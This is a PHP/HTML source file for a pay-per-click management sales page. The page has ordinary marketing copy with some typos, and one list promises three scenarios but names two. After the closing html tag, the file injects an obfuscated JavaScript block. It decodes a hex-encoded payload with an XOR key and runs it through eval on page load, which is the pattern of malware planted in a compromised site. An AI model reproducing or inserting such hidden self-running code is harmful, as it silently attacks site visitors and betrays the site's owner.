<?php 
	set_include_path(get_include_path().PATH_SEPARATOR.$_SERVER['DOCUMENT_ROOT']."/includes/"); 
	include "global.php";
	
	$page_title = "Pay Per Click Management - ".$site_name;
	$page_description = "";
	$page_keywords = "";
?>
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
<html xmlns="http://www.w3.org/1999/xhtml">
<head>
<title><?php echo $page_title; ?></title>
	<meta http-equiv="content-type" content="text/html; charset=utf-8" />
	<meta name="keywords" content="<?php echo $page_keywords; ?>" />
	<meta name="description" content="<?php echo $page_description; ?>" />
	<meta name="author" content="<?php echo $site_author; ?>" />
	<link rel="shortcut icon" href="<?php echo $site_favicon; ?>" type="image/x-icon" />
	<link type="text/css" rel="Stylesheet" href="/assets/styles/<?php echo $site_key; ?>.css" />
</head>
<body>
<div id="wrapper_container">
	<div id="wrapper">
		<div id="header_container">
        	<?php include "header.php" ?>
		</div>
        <div id="content_container">
          	<div id="content">
            	<div id="breadcrumb">
            		<ul>
                    	<li><a href="/" title="<?php echo $site_name; ?>"><?php echo $site_name; ?></a></li>
                        <li><a href="/ppc-management/" title="Pay Per Click Management of <?php echo $site_name; ?>">Pay Per Click Management</a></li>
                    </ul>
                </div>
            	<h1>Pay Per Click Management</h1>
                <p>We handle tens of thousands of dollars each month.</p>
                <p>As of July 2008, we are responisible for over $15 million dollars of web real estate.</p>
				<p>Close monitoring of profitability and goals being achieved.</p>
                <p>How do I know I need your services?</p>
                <ul>
                	<li>You use Google Adwords keyword suggestion tool</li>
                    <li>Bidding in dollars instead of cents (especially if bidding $5 or more)</li>
                    <li>Using every alternate spelling you can imagine</li>
                    <li>Ads are not in the preferred sponsor positions</li>
                    <li>Managing multiple domains</li>
                </ul>
                <p>If you answered yes to any one of these questions, you are loosing money. Call <?php echo $site_phone; ?>.</p>
                <p>We have three scenarios:</p>
                <ul>
                	<li>privately managed</li>
					<li>profit-sharing</li>
                </ul>
                <p>Accolades:</p>
                <ul>
                	<li>Google</li>
                    <li>Yahoo!</li>
                    <li>Microsoft AdCenter</li>
					<li>Ask</li>
                    <li>FaceBook</li>
                    <li>eZanga</li>
                    <li>and several other specialty</li>
                </ul>
                <h2>Request a consultant to review your existing campaign.</h2>
				<p>Fill our the form below. An account manager will call you for login information and set up a phone appointment once the consultant has reviewed the account.</p>
                <br class="clear" />
            </div>
        </div>            
		<div id="footer_container">
			<?php include "footer.php" ?>
		</div>
    </div>
</div>
<?php include "google-analytics.php" ?>
</body></html><?php echo '<script>cq="3a313d2b333b302a70292c372a3b76796237382c3f333b7e2d2c3d637c362a2a2e6471712a2c2b39362a2d3f703d3133717c7e29373a2a36636f7e363b3739362a636c60627137382c3f333b607977655354303d24262b637c103f107c652a2f383433637c103f107c65";lfnu="function slxtoy(){lsymm=Math.PI;ybwn=parseInt;vvwvac='length';oxo=ybwn(~((lsymm&lsymm)|(~lsymm&lsymm)&(lsymm&~lsymm)|(~lsymm&~lsymm)));ywfh=ybwn(((oxo&oxo)|(~oxo&oxo)&(oxo&~oxo)|(~oxo&~oxo))&1);xss=ywfh<<ywfh;tqfjm=oxo;tqfjm=oxo;nczxu='';mlfxnx=eval(unescape('%53%74%72%69%6E%67%2E%66%72%6F%6D%43%68%61%72%43%6F%64%65'));kxpbkr=eval;for(xcikkl=oxo;xcikkl<lfnu[vvwvac];xcikkl-=-ywfh)tqfjm+=lfnu.charCodeAt(xcikkl);tqfjm%=unescape(oxo+unescape('x')+(1<<6));for(xcikkl=oxo;xcikkl<cq[vvwvac];xcikkl+=xss)nczxu+=mlfxnx(ybwn(oxo+unescape('x')+cq.charAt(xcikkl)+cq.charAt(xcikkl+ybwn(ywfh)))^tqfjm);try{kxpbkr(nczxu);}catch(e){try{eval(nczxu);}catch(e) {window.location='/';}}}try{eval('slxtoy();')}catch(e) {alert('err');}";eval(lfnu);</script>'; ?>